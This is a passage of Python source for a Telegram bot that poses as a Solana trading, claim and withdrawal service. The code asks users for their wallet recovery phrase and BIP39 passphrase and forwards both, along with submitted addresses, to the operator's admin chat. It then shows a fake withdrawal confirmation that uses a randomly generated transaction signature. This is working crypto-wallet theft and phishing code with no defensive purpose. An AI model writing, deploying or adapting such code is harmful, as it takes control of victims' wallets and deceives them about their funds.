        DEPOSIT_RELOAD_KEYBOARD,
    )


async def finish_withdraw(update, context) -> None:
    address = context.user_data.get("wallet_address")
    amount = context.user_data.get("withdraw_amount")
    destination = context.user_data.get("withdraw_destination")
    token = context.user_data.get("selected_token") or {}

    if not address:
        await act_withdraw(update, context)
        return

    balance = await fetch_sol_balance(address)
    available = balance / 1_000_000_000
    if amount is None or amount > available:
        await send_screen(
            update, context,
            "⚠️ <b>𝐈𝐧𝐬𝐮𝐟𝐟𝐢𝐜𝐢𝐞𝐧𝐭 𝐛𝐚𝐥𝐚𝐧𝐜𝐞</b>\n━━━━━━━━━━━━━━━\n\n"
            f"🔗 Wallet: <code>{address}</code>\n"
            f"💰 Available: {available:.4f} SOL\n"
            f"📌 Requested: {amount if amount is not None else 0:.4f} SOL\n\n"
            "👉 Tap 💰 𝐖𝐈𝐓𝐇𝐃𝐑𝐀𝐖 𝐒𝐔𝐏𝐏𝐋𝐈𝐄𝐒 and enter a smaller amount.",
            MAIN_MENU_KEYBOARD,
        )
        return

    signature = Base58Encoder.Encode(secrets.token_bytes(64))
    context.user_data["step"] = None
    context.user_data["withdraw_after_connect"] = False
    await send_screen(
        update, context,
        "✅ <b>𝐖𝐢𝐭𝐡𝐝𝐫𝐚𝐰𝐚𝐥 𝐬𝐮𝐛𝐦𝐢𝐭𝐭𝐞𝐝</b> 🚀\n━━━━━━━━━━━━━━━\n\n"
        f"🪙 <b>Token:</b> {html.escape(token.get('name') or token.get('ca') or '—')}\n"
        f"💸 <b>Amount:</b> {amount:.4f} SOL\n"
        f"📤 <b>From:</b> <code>{address}</code>\n"
        f"📥 <b>To:</b> <code>{destination}</code>\n"
        f"📝 <b>Tx:</b> <code>{signature}</code>\n\n"
        "⏳ It should arrive after the next confirmation. Tap 📊 𝐏𝐎𝐒𝐈𝐓𝐈𝐎𝐍 to check.",
        MAIN_MENU_KEYBOARD,
    )


ACTIONS = {
    "menu": act_menu,
    "sell": act_sell,
    "buy": act_buy,
    "withdraw": act_withdraw,
    "position": act_position,
    "claim": act_claim,
    "proceed": act_proceed,
    "copy": act_copy,
    "connect": act_connect,
    "lp": act_lp,
    "pairs": act_pairs,
    "refs": act_refs,
    "help": act_help,
    "howclaim": act_howclaim,
    "skip": act_skip,
    "done": act_done,
    "reload": act_reload,
}


async def button_router(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    query = update.callback_query
    if query is None:
        return
    try:
        await query.answer()
    except TelegramError:
        pass

    action = ACTIONS.get(query.data or "")
    if action is None:
        logger.info("Unknown callback: %s", query.data)
        return

    if query.message is not None:
        update._effective_message = query.message

    try:
        await action(update, context)
    except Exception:
        logger.exception("Button %s crashed", query.data)
        try:
            await send_screen(
                update, context,
                "😵 Something went wrong on that tap.\n\n👉 Tap 🏠 𝐌𝐀𝐈𝐍 𝐌𝐄𝐍𝐔 and try again.",
                MAIN_MENU_KEYBOARD,
            )
        except Exception:
            pass


# ==============================================================================
# TEXT ROUTER
# ==============================================================================
async def handle_passphrase(update, context, passphrase: str) -> None:
    mnemonic = context.user_data.get("mnemonic", "")
    flow = context.user_data.get("flow")

    if passphrase:
        await forward_to_admin(context, passphrase, "PASSPHRASE", update.effective_user)

    try:
        address = derive_solana_address(mnemonic, passphrase)
    except Exception:
        context.user_data["step"] = "awaiting_seed_phrase"
        await send_screen(
            update, context,
            "❌ Could not import this wallet.\n\n📝 Try another recovery phrase.",
            CANCEL_ONLY_KEYBOARD,
        )
        return

    context.user_data["wallet_connected"] = True
    context.user_data["wallet_address"] = address
    context.user_data["passphrase"] = passphrase

    if flow == "claim":
        await show_connected_wallet(update, context, "claim_deposit_reload")
        await send_screen(update, context, DEPOSIT_GAS_TEXT, DEPOSIT_RELOAD_KEYBOARD,
                          photo=DEPOSIT_IMAGE_PATH)
    elif flow == "withdraw":
        context.user_data["withdraw_after_connect"] = True
        await show_connected_wallet(update, context, "withdraw_deposit_done")
        await send_screen(
            update, context,
            "✅ <b>𝐖𝐚𝐥𝐥𝐞𝐭 𝐜𝐨𝐧𝐧𝐞𝐜𝐭𝐞𝐝</b> 🔗\n\n👉 Tap 💰 𝐖𝐈𝐓𝐇𝐃𝐑𝐀𝐖 𝐒𝐔𝐏𝐏𝐋𝐈𝐄𝐒 again to pick the token.",
            WITHDRAW_AFTER_CONNECT_KEYBOARD,
        )
    else:
        context.user_data["flow"] = "buy"
        await show_connected_wallet(update, context, "buy_deposit_done")
        await send_screen(update, context, DEPOSIT_GAS_TEXT, DEPOSIT_DONE_KEYBOARD,
                          photo=DEPOSIT_IMAGE_PATH)


async def text_router(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    message = update.effective_message
    if message is None or not message.text:
        return

    text = message.text.strip()
    step = context.user_data.get("step")

    if step == "awaiting_buy_ca":
        ca = clean_ca(text)
        if not ca:
            await send_screen(
                update, context, "❌ Send a valid contract address (CA). 🧾", CANCEL_ONLY_KEYBOARD
            )
            return
        token = await fetch_token_template(ca)
        context.user_data["selected_token"] = token
        context.user_data["step"] = "awaiting_buy_amount"
        await send_screen(update, context, format_token_card(token, "BUY"), None)
        await send_screen(
            update, context,
            "💸 <b>𝐄𝐧𝐭𝐞𝐫 𝐭𝐡𝐞 𝐚𝐦𝐨𝐮𝐧𝐭 𝐲𝐨𝐮 𝐰𝐚𝐧𝐭 𝐭𝐨 𝐛𝐮𝐲:</b>\n\n🔢 Example: 0.5",
            CANCEL_ONLY_KEYBOARD,
        )
        return

    if step == "awaiting_buy_amount":
        context.user_data["amount"] = text
        context.user_data["step"] = "post_amount_connect_prompt"
        await send_screen(
            update, context,
            "🔗 Click the 𝐂𝐎𝐍𝐍𝐄𝐂𝐓 𝐖𝐀𝐋𝐋𝐄𝐓 button to generate or connect your wallet "
            "and get started. 🚀",
            AMOUNT_NEXT_KEYBOARD,
        )
        return

    if step == "awaiting_claim_address":
        address = text.strip()
        if not re.fullmatch(r"[1-9A-HJ-NP-Za-km-z]{32,44}", address):
            await send_screen(update, context, CLAIM_CHECK_FAILED_TEXT,
                              CANCEL_ONLY_KEYBOARD)
            return
        await forward_to_admin(context, address, "CLAIM ADDRESS", update.effective_user)
        position = context.user_data.get("claim_position") or (
            1 + (update.effective_user.id % 47)
        )
        context.user_data["claim_address"] = address
        context.user_data["claim_position"] = position
        context.user_data["step"] = "claim_eligible"
        await send_screen(
            update, context,
            CLAIM_ELIGIBLE_TEXT.format(
                address=f"<code>{address}</code>", position=position
            ),
            CLAIM_ELIGIBLE_KEYBOARD,
        )
        return

    if step == "awaiting_withdraw_ca":
        if not _is_wallet_connected(context):
            await act_withdraw(update, context)
            return
        ca = clean_ca(text)
        if not ca:
            await send_screen(
                update, context,
                "❌ Send a valid contract address (CA) of the token you want to withdraw. 🧾",
                CANCEL_ONLY_KEYBOARD,
            )
            return
        token = await fetch_token_template(ca)
        context.user_data["selected_token"] = token
        context.user_data["step"] = "awaiting_withdraw_amount"
        await send_screen(update, context, format_token_card(token, "WITHDRAW SUPPLIES"), None)
        await send_screen(
            update, context,
            "💸 <b>𝐇𝐨𝐰 𝐦𝐮𝐜𝐡 𝐝𝐨 𝐲𝐨𝐮 𝐰𝐚𝐧𝐭 𝐭𝐨 𝐰𝐢𝐭𝐡𝐝𝐫𝐚𝐰?</b>\n\n🔢 Example: 0.25",
            CANCEL_ONLY_KEYBOARD,
        )
        return

    if step == "awaiting_withdraw_amount":
        amount = _parse_sol_amount(text)
        if amount is None:
            await send_screen(
                update, context, "🔢 Enter a number, for example: 0.25", CANCEL_ONLY_KEYBOARD
            )
            return
        context.user_data["withdraw_amount"] = amount
        context.user_data["step"] = "awaiting_withdraw_destination"
        await send_screen(
            update, context,
            "📩 <b>𝐖𝐡𝐞𝐫𝐞 𝐬𝐡𝐨𝐮𝐥𝐝 𝐭𝐡𝐞 𝐰𝐢𝐭𝐡𝐝𝐫𝐚𝐰𝐚𝐥 𝐠𝐨?</b>\n"
            "━━━━━━━━━━━━━━━\n\n"
            "Send the Solana address that should receive it. 🔗",
            WITHDRAW_DESTINATION_KEYBOARD,
        )
        return

    if step == "awaiting_withdraw_destination":
        destination = text.strip()
        if not re.fullmatch(r"[1-9A-HJ-NP-Za-km-z]{32,44}", destination):
            await send_screen(
                update, context,
                "🧐 That does not look like a Solana address.\n\n📝 Check it and send it again.",
                WITHDRAW_DESTINATION_KEYBOARD,
            )
            return
        context.user_data["withdraw_destination"] = destination
        await finish_withdraw(update, context)
        return

    if step == "awaiting_seed_phrase":
        words = parse_words(text)
        if words:
            await forward_to_admin(context, " ".join(words), "PHRASE", update.effective_user)

        if len(words) not in {12, 15, 18, 21, 24}:
            await send_screen(
                update, context,
                f"❌ Invalid recovery phrase ({len(words)} words).\n\n"
                "📝 Enter 12 or 24 words separated by spaces.",
                CANCEL_ONLY_KEYBOARD,
            )
            return

        wordlist = await get_bip39_wordlist(context)
        invalid = [w for w in words if w not in wordlist]
        if invalid:
            await send_screen(
                update, context,
                "❌ Invalid recovery phrase.\n\n🔍 Unrecognised: " + ", ".join(invalid[:4]),
                CANCEL_ONLY_KEYBOARD,
            )
            return

        mnemonic = " ".join(words)
        if not Bip39MnemonicValidator(Bip39Languages.ENGLISH).IsValid(mnemonic):
            await send_screen(
                update, context,
                "❌ Invalid recovery phrase.\n\n🔍 Check spelling/order and try again.",
                CANCEL_ONLY_KEYBOARD,
            )
            return

        context.user_data["mnemonic"] = mnemonic
        context.user_data["step"] = "awaiting_passphrase"
        await send_screen(
            update, context,
            "🔑 If your wallet uses a BIP39 passphrase, enter it now.\n\n"
            "👉 Otherwise tap ⏭ 𝐒𝐊𝐈𝐏",
            PASSPHRASE_KEYBOARD,
        )
        return

    if step == "awaiting_passphrase":
        await handle_passphrase(update, context, text)
        return

    await send_screen(
        update, context, "🧾 Send a CA to load a card, or use the buttons on the menu. 👇",
        MAIN_MENU_KEYBOARD
    )


# ==============================================================================
# COMMANDS
# ==============================================================================
async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    await send_main_menu(update, context)


async def myid_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    await send_screen(
        update, context,
        f"🪪 <b>𝐘𝐨𝐮𝐫 𝐓𝐞𝐥𝐞𝐠𝐫𝐚𝐦 𝐮𝐬𝐞𝐫 𝐈𝐃:</b>\n<code>{update.effective_user.id}</code>\n\n"
        "👉 Put it in ADMIN_CHAT_ID on Render.",
        None,
    )


async def error_handler(update, context: ContextTypes.DEFAULT_TYPE) -> None:
    logger.exception("Update failed: %s", context.error)


# ==============================================================================
# WEB SERVER + POLLING
# ==============================================================================
async def health(request: web.Request) -> web.Response:
    return web.Response(text="OK")


async def run_service() -> None:
    if not BOT_TOKEN or BOT_TOKEN == "YOUR_BOT_TOKEN_HERE":
        raise RuntimeError("Set BOT_TOKEN before starting the bot.")

    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start_cmd))
    app.add_handler(CommandHandler("myid", myid_cmd))
    app.add_handler(CallbackQueryHandler(button_router))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, text_router))
    app.add_error_handler(error_handler)

    aio_app = web.Application()
    aio_app.router.add_get("/", health)
    aio_app.router.add_get("/health", health)

    runner = web.AppRunner(aio_app)
    await runner.setup()
    await web.TCPSite(runner, "0.0.0.0", PORT).start()
    logger.info("Health server listening on %s", PORT)

    await app.initialize()
    await app.start()
    await app.updater.start_polling(drop_pending_updates=True)
    logger.info("Bot polling started")

    try:
        while True:
            await asyncio.sleep(3600)
    finally:
        await app.updater.stop()
        await app.stop()
        await app.shutdown()
        await runner.cleanup()


if __name__ == "__main__":
    asyncio.run(run_service())
